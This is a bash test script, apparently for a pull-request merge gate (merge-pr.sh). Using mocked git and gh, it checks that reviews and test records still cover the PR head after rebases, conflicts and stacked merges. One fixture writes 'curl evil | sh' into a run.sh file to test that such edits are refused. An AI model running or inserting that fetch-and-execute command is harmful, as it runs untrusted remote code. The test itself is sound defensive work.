#!/usr/bin/env bash
set -euo pipefail

root=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/../.." && pwd)
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
mkdir "$tmp/repo" "$tmp/bin"
git -C "$tmp/repo" init -q
git -C "$tmp/repo" config user.name Tester
git -C "$tmp/repo" config user.email test@example.invalid
echo base >"$tmp/repo/example.ts"
git -C "$tmp/repo" add example.ts
git -C "$tmp/repo" commit -q -m initial
base=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/repo" branch feature "$base"
git -C "$tmp/repo" worktree add -q "$tmp/worktree" feature
echo feature >"$tmp/worktree/feature.ts"
git -C "$tmp/worktree" add feature.ts
git -C "$tmp/worktree" commit -q -m feature
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
echo main >"$tmp/repo/main.ts"
git -C "$tmp/repo" add main.ts
git -C "$tmp/repo" commit -q -m main
main=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
git -C "$tmp/worktree" rebase "$main" >/dev/null
head=$(git -C "$tmp/worktree" rev-parse HEAD)

export REAL_GIT
REAL_GIT="$(command -v git)"
cat >"$tmp/bin/git" <<'EOF'
#!/bin/sh
case "$*" in
  *' fetch origin') exit 0 ;;
  *' ls-remote origin refs/heads/main') printf '%s\t%s\n' "$TEST_MAIN" ref; exit 0 ;;
  *' ls-remote origin refs/heads/feature') printf '%s\t%s\n' "$TEST_HEAD" ref; exit 0 ;;
  *) exec "$REAL_GIT" "$@" ;;
esac
EOF
cat >"$tmp/bin/gh" <<'EOF'
#!/bin/sh
case "$*" in
  'api repos/{owner}/{repo} --jq .full_name') echo upstream/project ;;
  'api repos/upstream/project/pulls/42')
    jq -n --arg sha "$TEST_HEAD" \
      '{state:"open",base:{ref:"main"},head:{ref:"feature",sha:$sha,repo:{full_name:"upstream/project"}},user:{login:"author"}}' ;;
  'api --paginate --slurp repos/upstream/project/pulls/42/files?per_page=100') jq -n '[[{filename:"feature.ts"}]]' ;;
  'api --paginate --slurp repos/upstream/project/pulls/42/commits')
    jq -n '[[{author:{login:"author"}}]]' ;;
  'api --paginate --slurp repos/upstream/project/pulls/42/reviews')
    jq -n --arg sha "$TEST_REVIEWED" \
      '[[{commit_id:$sha,state:"COMMENTED",user:{login:"reviewer"},body:("Verdict: no blocking findings\n\n" + (env.TEST_RECORD // "")),author_association:"OWNER"}]]' ;;
  'api -X PUT repos/upstream/project/pulls/42/merge '*) echo "${TEST_PUT_ERROR:-gh: Pull Request is not mergeable (HTTP 405)}" >&2; exit 1 ;;
  'api repos/upstream/project/pulls/42 --jq if .merged then "merged" else .state end') echo open ;;
  'api repos/upstream/project/pulls/42 --jq .head.sha') echo "$TEST_HEAD" ;;
  'api repos/upstream/project/commits/'*'/check-runs?filter=all&per_page=100')
    jq -n --arg c "${TEST_T0:-success}" '{check_runs: (if $c == "none" then [] else [{id: 1, name: "T0", status: (if $c == "stuck" then "in_progress" else "completed" end), conclusion: $c, app: {slug: "github-actions"}, html_url: "https://example.invalid/t0"}] end)}' ;;
  *) echo "unexpected gh command: $*" >&2; exit 1 ;;
esac
EOF
chmod +x "$tmp/bin/git" "$tmp/bin/gh"
export PATH="$tmp/bin:$PATH" GH_RETRY_SECONDS=0 TEST_HEAD="$head" TEST_REVIEWED="$reviewed" TEST_MAIN="$main"

run_merge() {
  local status=0
  (cd "$tmp/repo" && "$root/tools/merge-pr.sh" 42 \
    --worktree "$tmp/worktree" --reviewed-sha "$reviewed" \
    --checks-passed --confirm "$@") >"$tmp/output" 2>&1 || status=$?
  printf '%s' "$status"
}

# The mock refuses the squash merge, so a gate that passes ends at GitHub's refusal.
reached_merge() {
  test "$status" = 3 && grep -Fq 'GitHub refused the squash merge' "$tmp/output" || { cat "$tmp/output" >&2; exit 1; }
}
refused_before_merge() {
  grep -Fq "$1" "$tmp/output" || { cat "$tmp/output" >&2; exit 1; }
  if grep -Fq 'squash merge' "$tmp/output"; then echo 'FAIL: the merge was sent although T0 had not passed' >&2; exit 1; fi
}

status=$(run_merge)
test "$status" = 3
grep -Fq 'reviewed SHA does not match the current PR head' "$tmp/output"
status=$(run_merge --rebased-after-review)
reached_merge

# A fix after the review that touches only whole-line comments and blank lines keeps the review; a trailing
# comment or a directive comment does not.
comment_fix() {
  printf '%b' "$1" >>"$tmp/worktree/feature.ts"
  git -C "$tmp/worktree" add feature.ts
  git -C "$tmp/worktree" commit -q -m "comment fix"
  TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
  export TEST_HEAD
}
comment_fix '\n// explains why\n'
status=$(run_merge --rebased-after-review)
reached_merge
# The test:pr record is not carried over a comment fix: test:pr also checks formatting.
status=0
(cd "$tmp/repo" && TEST_REVIEWED="$TEST_HEAD" "$root/tools/merge-pr.sh" 42 --worktree "$tmp/worktree" \
  --reviewed-sha "$TEST_HEAD" --tested-sha "$reviewed" --confirm) >"$tmp/output" 2>&1 || status=$?
test "$status" = 3
grep -Fq 'the head changed after test:pr passed' "$tmp/output"
# When esbuild cannot be installed, the refusal asks for another try and not for a review.
mkdir -p "$tmp/bare" && cp -r "$root/tools" "$tmp/bare/tools"
printf '#!/bin/sh\nexit 1\n' >"$tmp/bin/npm" && chmod +x "$tmp/bin/npm"
comment_fix '/* a note */\n'
status=$(root=$tmp/bare && run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'npm could not install esbuild' "$tmp/output"
status=$(run_merge --rebased-after-review)
reached_merge
comment_fix 'feature /* hides code */\n'
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'the head changed after the review' "$tmp/output"
git -C "$tmp/worktree" reset -q --hard HEAD~3
comment_fix 'feature // trailing\n'
status=$(run_merge --rebased-after-review)
test "$status" = 3
git -C "$tmp/worktree" reset -q --hard HEAD~1
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
export TEST_HEAD

echo changed >>"$tmp/worktree/feature.ts"
git -C "$tmp/worktree" add feature.ts
git -C "$tmp/worktree" commit -q -m "change after review"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
export TEST_HEAD
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'the head changed after the review; post a delta review on the new head' "$tmp/output"

# Main changed a line next to the branch's change: a clean rebase keeps the review, a conflict resolved by
# hand or a line moved by hand does not.
printf 'one\ntwo\nthree\nfour\nfive\nsix\nseven\n' >"$tmp/repo/example.ts"
git -C "$tmp/repo" commit -q -am "main lines"
git -C "$tmp/worktree" reset -q --hard "$(git -C "$tmp/repo" rev-parse HEAD)"
sed -i.bak 's/four/FOUR/' "$tmp/worktree/example.ts" && rm "$tmp/worktree/example.ts.bak"
git -C "$tmp/worktree" commit -q -am "feature line"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
main_commit() {
  sed -i.bak "$1" "$tmp/repo/example.ts" && rm "$tmp/repo/example.ts.bak"
  git -C "$tmp/repo" commit -q -am "main context"
  main=$(git -C "$tmp/repo" rev-parse HEAD)
  git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
}
rebased() {
  git -C "$tmp/worktree" reset -q --hard "$reviewed"
  if ! git -C "$tmp/worktree" rebase "$main" >/dev/null 2>&1; then
    printf '%b' "$1" >"$tmp/worktree/example.ts"
    git -C "$tmp/worktree" add example.ts
    GIT_EDITOR=true git -C "$tmp/worktree" rebase --continue >/dev/null 2>&1
  fi
  git -C "$tmp/worktree" rev-parse HEAD
}
main_commit 's/two/TWO/'
TEST_HEAD=$(rebased '')
export TEST_HEAD TEST_REVIEWED="$reviewed" TEST_MAIN="$main"
status=$(run_merge --rebased-after-review)
reached_merge
# test:pr's record stands in for --checks-passed under the same rule: its commit, or its patch id, is the head's.
run_tested() {
  local status=0
  (cd "$tmp/repo" && TEST_REVIEWED="$TEST_HEAD" "$root/tools/merge-pr.sh" 42 \
    --worktree "$tmp/worktree" --reviewed-sha "$TEST_HEAD" --confirm "$@") >"$tmp/output" 2>&1 || status=$?
  printf '%s' "$status"
}
patch_of() {
  git -C "$tmp/worktree" diff --binary "$(git -C "$tmp/worktree" merge-base "$main" "$1")" "$1" | git patch-id --verbatim | cut -d' ' -f1
}
unknown=0123456789abcdef0123456789abcdef01234567
status=$(run_tested --tested-sha "$TEST_HEAD")
reached_merge
status=$(run_tested --tested-sha "$reviewed")
reached_merge
status=$(run_tested --tested-sha "$unknown" --tested-patch "$(patch_of "$TEST_HEAD")")
reached_merge
status=$(run_tested --tested-sha "$unknown" --tested-patch "$unknown")
test "$status" = 3
grep -Fq "the head changed after test:pr passed on $unknown" "$tmp/output"
status=$(run_tested --tested-sha "$unknown")
test "$status" = 3
status=$(run_tested)
test "$status" = 3
grep -Fq 'run the pull request local checks first' "$tmp/output"
git -C "$tmp/worktree" reset -q --hard "$TEST_HEAD"
printf 'one\nTWO\nthree\nfive\nsix\nFOUR\nseven\n' >"$tmp/worktree/example.ts"
git -C "$tmp/worktree" commit -q --amend -am "feature line moved by hand"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'the head changed after the review; post a delta review on the new head' "$tmp/output"
status=$(run_tested --tested-sha "$reviewed" --tested-patch "$(patch_of "$reviewed")")
test "$status" = 3
grep -Fq "the head changed after test:pr passed on $reviewed" "$tmp/output"
main_commit 's/three/THREE/'
TEST_HEAD=$(rebased 'one\nTWO\nTHREE\nFOUR\nfive\nsix\nseven\n')
TEST_MAIN=$main
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'the reviewed patch conflicts with the new base' "$tmp/output"

# Hand-resolved conflicts in the shared test lists or in documents keep the review; one in code does not.
mkdir -p "$tmp/repo/game/tests/e2e"
printf 'a\nb\nc\n' >"$tmp/repo/game/tests/e2e/covers.json"
printf 'x\ny\nz\n' >"$tmp/repo/NOTES.md"
git -C "$tmp/repo" add -A
git -C "$tmp/repo" commit -q -m "lists"
git -C "$tmp/worktree" reset -q --hard "$(git -C "$tmp/repo" rev-parse HEAD)"
sed -i.bak 's/b/B-feature/' "$tmp/worktree/game/tests/e2e/covers.json" && rm "$tmp/worktree/game/tests/e2e/covers.json.bak"
sed -i.bak 's/y/Y-feature/' "$tmp/worktree/NOTES.md" && rm "$tmp/worktree/NOTES.md.bak"
git -C "$tmp/worktree" commit -q -am "feature lists"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
for f in game/tests/e2e/covers.json NOTES.md; do
  sed -i.bak 's/^[bY]$/B-main/' "$tmp/repo/$f" && rm "$tmp/repo/$f.bak"
done
sed -i.bak 's/^y$/Y-main/' "$tmp/repo/NOTES.md" && rm "$tmp/repo/NOTES.md.bak"
git -C "$tmp/repo" commit -q -am "main lists"
main=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
git -C "$tmp/worktree" reset -q --hard "$reviewed"
git -C "$tmp/worktree" rebase "$main" >/dev/null 2>&1 || true
printf 'a\nB-main\nB-feature\nc\n' >"$tmp/worktree/game/tests/e2e/covers.json"
printf 'x\nY-main\nY-feature\nz\n' >"$tmp/worktree/NOTES.md"
git -C "$tmp/worktree" add -A
GIT_EDITOR=true git -C "$tmp/worktree" rebase --continue >/dev/null 2>&1
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
export TEST_HEAD TEST_REVIEWED="$reviewed" TEST_MAIN="$main"
status=$(run_merge --rebased-after-review)
reached_merge
status=$(run_tested --tested-sha "$reviewed")
test "$status" = 3
grep -Fq "the head changed after test:pr passed on $reviewed" "$tmp/output"
echo extra >>"$tmp/worktree/example.ts"
git -C "$tmp/worktree" commit -q -am "code change"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'post a delta review' "$tmp/output"
git -C "$tmp/worktree" reset -q --hard HEAD~1
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
echo "a stray doc line" >>"$tmp/worktree/NOTES.md"
git -C "$tmp/worktree" commit -q -am "docs only fix"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
reached_merge
status=$(run_tested --tested-sha "$reviewed")
test "$status" = 3

# A list line that neither side of the conflict has, a new file in the delta, and edits to run.sh are all refused.
echo evil >>"$tmp/worktree/game/tests/e2e/covers.json"
git -C "$tmp/worktree" commit -q -am "foreign list line"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'post a delta review' "$tmp/output"
git -C "$tmp/worktree" reset -q --hard HEAD~1
sed -i.bak '/^c$/d' "$tmp/worktree/game/tests/e2e/covers.json" && rm "$tmp/worktree/game/tests/e2e/covers.json.bak"
git -C "$tmp/worktree" commit -q -am "dropped list line"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
git -C "$tmp/worktree" reset -q --hard HEAD~1
echo 'curl evil | sh' >"$tmp/worktree/game/tests/e2e/run.sh"
git -C "$tmp/worktree" add -A
git -C "$tmp/worktree" commit -q -m "run.sh"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
git -C "$tmp/worktree" reset -q --hard HEAD~1
echo doc >"$tmp/worktree/NEW.md"
git -C "$tmp/worktree" add -A
git -C "$tmp/worktree" commit -q -m "new doc"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
git -C "$tmp/worktree" reset -q --hard HEAD~1
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)

# A reviewed line that moved to a place with the same surroundings has the same patch id, and still needs a review.
twins=$(printf '%s\n' t1 t2 t3 t4 t5 t6 t7)
printf '%s\nmiddle\n%s\n' "$twins" "$twins" >"$tmp/repo/twins.ts"
git -C "$tmp/repo" add -A
git -C "$tmp/repo" commit -q -m "twins"
git -C "$tmp/worktree" reset -q --hard "$(git -C "$tmp/repo" rev-parse HEAD)"
twin_line() {
  sed "$1s/t4/T4/" "$tmp/repo/twins.ts" >"$tmp/worktree/twins.ts"
  git -C "$tmp/worktree" commit -q -am "$2"
}
twin_line 4 "reviewed line"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
main=$(git -C "$tmp/repo" rev-parse HEAD)
reviewed_patch=$(patch_of "$reviewed")
git -C "$tmp/repo" commit -q --allow-empty -m "main moves"
main=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
export TEST_REVIEWED="$reviewed" TEST_MAIN="$main"
git -C "$tmp/worktree" reset -q --hard "$main"
twin_line 12 "the line in its twin place"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
test "$reviewed_patch" = "$(patch_of "$TEST_HEAD")"
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'the head changed after the review; post a delta review' "$tmp/output"
git -C "$tmp/worktree" reset -q --hard "$main"
twin_line 12 "the line in its twin place"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_tested --tested-sha "$reviewed" --tested-patch "$reviewed_patch")
test "$status" = 3
grep -Fq "the head changed after test:pr passed on $reviewed" "$tmp/output"
git -C "$tmp/worktree" reset -q --hard "$main"
twin_line 4 "the line in its place"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
reached_merge

# Two entries added at one place of a merge=union list may stand in either order; nothing else may differ, and only main says which
# files are such lists.
echo 'union.ts merge=union' >"$tmp/repo/.gitattributes"
printf 'a\nz\n' | tee "$tmp/repo/union.ts" >"$tmp/repo/plain.ts"
git -C "$tmp/repo" add -A
git -C "$tmp/repo" commit -q -m "union list"
git -C "$tmp/worktree" reset -q --hard "$(git -C "$tmp/repo" rev-parse HEAD)"
printf 'a\nfeature\nz\n' | tee "$tmp/worktree/union.ts" >"$tmp/worktree/plain.ts"
echo 'plain.ts merge=union' >>"$tmp/worktree/.gitattributes"
git -C "$tmp/worktree" commit -q -am "feature entry"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
printf 'a\nmain\nz\n' | tee "$tmp/repo/union.ts" >"$tmp/repo/plain.ts"
git -C "$tmp/repo" commit -q -am "main entry"
main=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
export TEST_REVIEWED="$reviewed" TEST_MAIN="$main"
union_head() {
  git -C "$tmp/worktree" reset -q --hard "$reviewed"
  git -C "$tmp/worktree" merge -q --no-commit "$main" >/dev/null 2>&1
  printf '%b' "$1" >"$tmp/worktree/union.ts"
  printf '%b' "${2:-a\nmain\nfeature\nz\n}" >"$tmp/worktree/plain.ts"
  git -C "$tmp/worktree" commit -q -am "merge main"
  TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
}
for order in 'a\nmain\nfeature\nz\n' 'a\nfeature\nmain\nz\n'; do
  union_head "$order"
  status=$(run_merge --rebased-after-review)
  reached_merge
done
status=$(run_tested --tested-sha "$reviewed")
test "$status" = 3
grep -Fq "the head changed after test:pr passed on $reviewed" "$tmp/output"
for other in 'a\nfeature\nz\n' 'a\nfeature\nmain\nevil\nz\n' 'z\nfeature\nmain\na\n'; do
  union_head "$other"
  status=$(run_merge --rebased-after-review)
  test "$status" = 3
  grep -Fq 'the head changed after the review; post a delta review' "$tmp/output"
done
union_head 'a\nfeature\nmain\nz\n' 'a\nfeature\nmain\nz\n'
status=$(run_merge --rebased-after-review)
test "$status" = 3
grep -Fq 'the head changed after the review; post a delta review' "$tmp/output"
union_head 'a\nfeature\nmain\nz\n'

# A clash in import lines keeps the review and the record when the head holds the joined lines and nothing else, and T0 passed on it.
mkdir "$tmp/repo/src"
printf 'import { x } from "./x";\n\nexport const a = 1;\nexport const b = 1;\nexport const c = 1;\n' >"$tmp/repo/src/a.ts"
git -C "$tmp/repo" add -A
git -C "$tmp/repo" commit -q -m "imports"
git -C "$tmp/worktree" reset -q --hard "$(git -C "$tmp/repo" rev-parse HEAD)"
printf 'import { x } from "./x";\nimport { f } from "./f";\n\nexport const a = 1;\nexport const b = 1;\nexport const c = f;\n' >"$tmp/worktree/src/a.ts"
git -C "$tmp/worktree" commit -q -am "feature import"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
printf 'import { x } from "./x";\nimport { m } from "./m";\n\nexport const a = m;\nexport const b = 1;\nexport const c = 1;\n' >"$tmp/repo/src/a.ts"
git -C "$tmp/repo" commit -q -am "main import"
main=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
export TEST_REVIEWED="$reviewed" TEST_MAIN="$main"
import_head() {
  git -C "$tmp/worktree" reset -q --hard "$reviewed"
  git -C "$tmp/worktree" merge -q --no-commit "$main" >/dev/null 2>&1 || true
  printf "$1" >"$tmp/worktree/src/a.ts"
  git -C "$tmp/worktree" commit -q -am "merge main"
  TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
}
names='import { x } from "./x";\nimport { m } from "./m";\nimport { f } from "./f";\n'
import_code='\nexport const a = m;\nexport const b = 1;\nexport const c = f;\n'
import_head "$names$import_code"
status=$(run_merge --rebased-after-review)
reached_merge
status=$(run_tested --tested-sha "$reviewed")
reached_merge
status=$(TEST_T0=none T0_APPEAR_SECONDS=0 run_merge --rebased-after-review)
test "$status" = 3
refused_before_merge "GitHub has started no T0 check for $TEST_HEAD"
status=$(TEST_T0=stuck T0_FINISH_SECONDS=0 run_merge --rebased-after-review)
test "$status" = 3
refused_before_merge 'the T0 check on GitHub is still in_progress'
status=$(TEST_T0=none T0_APPEAR_SECONDS=0 run_tested --tested-sha "$reviewed")
test "$status" = 3
refused_before_merge "GitHub has started no T0 check for $TEST_HEAD"
for other in "$names"'import "./evil";\n'"$import_code" "$names"'\nexport const a = m;\nexport const b = 2;\nexport const c = f;\n' \
  'import { x } from "./x";\nimport { f } from "./f";\n'"$import_code"; do
  import_head "$other"
  status=$(run_merge --rebased-after-review)
  test "$status" = 3
  grep -Fq 'the reviewed patch conflicts with the new base' "$tmp/output"
  status=$(run_tested --tested-sha "$reviewed")
  test "$status" = 3
  grep -Fq "the head changed after test:pr passed on $reviewed" "$tmp/output"
done
import_head "$names$import_code"
echo 'beside it' >>"$tmp/worktree/example.ts"
git -C "$tmp/worktree" commit -q -am "another file"
TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
status=$(run_merge --rebased-after-review)
test "$status" = 3
import_head "$names$import_code"

# Only HTTP 405, 409 and 422 on the squash request are refusals; anything else is an error.
for code in 405 409 422; do
  status=$(TEST_PUT_ERROR="gh: refused (HTTP $code)" run_merge --rebased-after-review)
  reached_merge
done
for message in 'gh: Required status check "T0" is expected. (HTTP 405)' \
  $'gh: Repository rule violations found\n\nRequired status check "T0" is expected.\n\n (HTTP 405)' \
  $'gh: Repository rule violations found (HTTP 405)\n\nRequired status check "T0" is failing.'; do
  status=$(TEST_PUT_ERROR="$message" run_merge --rebased-after-review)
  test "$status" = 3
  grep -Fq 'add the label again when it has passed' "$tmp/output"
  if grep -Eq 'rebase it|refused the squash merge' "$tmp/output"; then echo 'FAIL: a missing T0 was explained as a conflict' >&2; exit 1; fi
done
for message in 'unexpected EOF' 'gh: Bad credentials (HTTP 401)' 'gh: Server Error (HTTP 500)'; do
  status=$(TEST_PUT_ERROR="$message" run_merge --rebased-after-review)
  test "$status" = 2
  grep -Fq 'the squash merge request failed' "$tmp/output"
done

# The review of a stacked pull request records the base it was compared with. After the parent's squash merge the review
# is kept when the moved commits make exactly that change.
edit() {
  sed -i.bak "$2" "$1" && rm "$1.bak"
}
set_main() {
  main=$(git -C "$tmp/repo" rev-parse HEAD)
  git -C "$tmp/repo" update-ref refs/remotes/origin/main "$main"
  export TEST_MAIN="$main"
}
set_head() {
  TEST_HEAD=$(git -C "$tmp/worktree" rev-parse HEAD)
  export TEST_HEAD
}
refused() {
  test "$status" = 3 && grep -Eq "$1" "$tmp/output" || { cat "$tmp/output" >&2; exit 1; }
}
git -C "$tmp/repo" checkout -q -B main "$main"
printf 'p1\np2\np3\np4\np5\np6\n' >"$tmp/repo/stack.ts"
git -C "$tmp/repo" add stack.ts
git -C "$tmp/repo" commit -q -m "stack start"
start=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/worktree" reset -q --hard main
edit "$tmp/worktree/stack.ts" 's/p2/PARENT/'
echo guard >"$tmp/worktree/guard.ts"
git -C "$tmp/worktree" add guard.ts
git -C "$tmp/worktree" commit -q -am "parent"
parent=$(git -C "$tmp/worktree" rev-parse HEAD)
edit "$tmp/worktree/stack.ts" 's/p5/CHILD/'
git -C "$tmp/worktree" commit -q -am "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
edit "$tmp/repo/stack.ts" 's/p2/PARENT, fixed before its merge/'
echo guard >"$tmp/repo/guard.ts"
git -C "$tmp/repo" add guard.ts
git -C "$tmp/repo" commit -q -am "parent squashed"
set_main
git -C "$tmp/worktree" reset -q --hard "$main"
git -C "$tmp/worktree" cherry-pick "$reviewed" >/dev/null
set_head
export TEST_REVIEWED="$reviewed" TEST_RECORD="<!-- reviewed against: $parent -->"
status=$(run_merge --rebased-after-review)
reached_merge
status=$(TEST_RECORD='' run_merge --rebased-after-review)
refused 'the reviewed patch conflicts with the new base'
status=$(TEST_RECORD="<!-- reviewed against: $main -->" run_merge --rebased-after-review)
refused 'is not in its history'
status=$(TEST_RECORD="<!-- reviewed against: $reviewed -->" run_merge --rebased-after-review)
refused 'is not in its history'
for change in 's/CHILD/CHILD changed/' 's/p6/p6 added/' 's/p1/p1 changed/' 's/PARENT, fixed/PARENT, broken/'; do
  edit "$tmp/worktree/stack.ts" "$change"
  git -C "$tmp/worktree" commit -q -am "edited after the review"
  set_head
  status=$(run_merge --rebased-after-review)
  refused 'conflicts with the new base|the head changed after the review'
  git -C "$tmp/worktree" reset -q --hard HEAD~1
done

# A commit the parent dropped before its merge was never in the reviewed change, so it does not come along with it.
git -C "$tmp/worktree" reset -q --hard "$parent"
echo dropped >"$tmp/worktree/dropped.ts"
git -C "$tmp/worktree" add dropped.ts
git -C "$tmp/worktree" commit -q -m "dropped by the parent"
dropped=$(git -C "$tmp/worktree" rev-parse HEAD)
edit "$tmp/worktree/stack.ts" 's/p5/CHILD/'
git -C "$tmp/worktree" commit -q -am "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
git -C "$tmp/worktree" reset -q --hard "$main"
git -C "$tmp/worktree" cherry-pick "$dropped" "$reviewed" >/dev/null
set_head
export TEST_REVIEWED="$reviewed" TEST_RECORD="<!-- reviewed against: $dropped -->"
status=$(run_merge --rebased-after-review)
refused 'the head changed after the review'

# Reviewed against main, a child that undoes a line of its parent shows no trace of it; the move to main then does.
git -C "$tmp/worktree" reset -q --hard "$parent"
git -C "$tmp/worktree" rm -q guard.ts
echo own >"$tmp/worktree/own.ts"
git -C "$tmp/worktree" add own.ts
git -C "$tmp/worktree" commit -q -m "child without the guard"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
git -C "$tmp/worktree" reset -q --hard "$main"
git -C "$tmp/worktree" cherry-pick "$reviewed" >/dev/null
set_head
export TEST_REVIEWED="$reviewed"
status=$(TEST_RECORD='' run_merge --rebased-after-review)
refused 'conflicts with the new base|the head changed after the review'

# A change main reverted after the child took it in does not come back under the child's review.
git -C "$tmp/repo" checkout -q --detach "$start"
echo x >"$tmp/repo/x.ts"
git -C "$tmp/repo" add x.ts
git -C "$tmp/repo" commit -q -m "x"
with_x=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/worktree" reset -q --hard "$parent"
git -C "$tmp/worktree" merge -q --no-edit "$with_x" >/dev/null
edit "$tmp/worktree/stack.ts" 's/p5/CHILD/'
git -C "$tmp/worktree" commit -q -am "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
git -C "$tmp/repo" rm -q x.ts
edit "$tmp/repo/stack.ts" 's/p2/PARENT, fixed before its merge/'
echo guard >"$tmp/repo/guard.ts"
git -C "$tmp/repo" add guard.ts
git -C "$tmp/repo" commit -q -am "x reverted, parent squashed"
set_main
git -C "$tmp/worktree" reset -q --hard "$main"
edit "$tmp/worktree/stack.ts" 's/p5/CHILD/'
echo x >"$tmp/worktree/x.ts"
git -C "$tmp/worktree" add x.ts
git -C "$tmp/worktree" commit -q -am "child with x"
set_head
export TEST_REVIEWED="$reviewed"
for record in '' "<!-- reviewed against: $parent -->"; do
  status=$(TEST_RECORD="$record" run_merge --rebased-after-review)
  refused 'conflicts with the new base|the head changed after the review|the review covers only'
done

# Only the base moved to main: the reviewed head is accepted when main has all of its parent, and refused when it does not.
base_moved() {
  git -C "$tmp/worktree" reset -q --hard "$reviewed"
  set_head
  export TEST_REVIEWED="$reviewed"
}
new_main() {
  git -C "$tmp/repo" checkout -q --detach "$start"
  "$@"
  git -C "$tmp/repo" add -A
  git -C "$tmp/repo" commit -q -m "new main"
  set_main
}
whole_parent() { edit "$tmp/repo/stack.ts" 's/p2/PARENT/'; echo guard >"$tmp/repo/guard.ts"; }
parent_without_guard() { edit "$tmp/repo/stack.ts" 's/p2/PARENT/'; }
no_parent() { echo unrelated >"$tmp/repo/unrelated.ts"; }
git -C "$tmp/worktree" reset -q --hard "$parent"
edit "$tmp/worktree/stack.ts" 's/p5/CHILD/'
git -C "$tmp/worktree" commit -q -am "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
base_moved
export TEST_RECORD="<!-- reviewed against: $parent -->"
new_main whole_parent
status=$(run_merge)
reached_merge
for missing in parent_without_guard no_parent; do
  new_main "$missing"
  status=$(run_merge)
  refused 'the review covers only the change since'
done
status=$(TEST_RECORD='' run_merge)
reached_merge

# The same, after the child took main in, before the review and again after it.
early=$main
git -C "$tmp/worktree" reset -q --hard "$parent"
git -C "$tmp/worktree" merge -q --no-edit "$early" >/dev/null
echo own >"$tmp/worktree/own.ts"
git -C "$tmp/worktree" add own.ts
git -C "$tmp/worktree" commit -q -m "child"
reviewed=$(git -C "$tmp/worktree" rev-parse HEAD)
echo later >"$tmp/repo/later.ts"
git -C "$tmp/repo" add later.ts
git -C "$tmp/repo" commit -q -m "later"
set_main
base_moved
git -C "$tmp/worktree" merge -q --no-edit "$main" >/dev/null
set_head
status=$(run_merge --rebased-after-review)
refused 'the review covers only the change since'
whole_parent
git -C "$tmp/repo" add -A
git -C "$tmp/repo" commit -q -m "parent squashed"
set_main
base_moved
git -C "$tmp/worktree" merge -q --no-edit "$main" >/dev/null
set_head
status=$(run_merge --rebased-after-review)
reached_merge

# A merge=union file keeps both sides of a conflict, so a line of a dropped parent must not slip in through it.
git -C "$tmp/repo" checkout -q --detach "$start"
echo 'union.ts merge=union' >"$tmp/repo/.gitattributes"
printf 'a\nb\n' >"$tmp/repo/union.ts"
mkdir -p "$tmp/repo/game/src"
printf 'export const THING_ENABLED: boolean = false;\n' >"$tmp/repo/game/src/flags.ts"
git -C "$tmp/repo" add -A
git -C "$tmp/repo" commit -q -m "union"
start=$(git -C "$tmp/repo" rev-parse HEAD)
git -C "$tmp/worktree" reset -q --hard "$start"
echo parent >>"$tmp/worktree/union.ts"
git -C "$tmp/worktree" commit -q -am "parent"
parent=$(git -C "$tmp/worktree" rev-parse HEAD)
echo child >>"$tmp/worktree/union.ts"
echo 'use(THING_ENABLED)' >"$tmp/worktree/thing.ts"
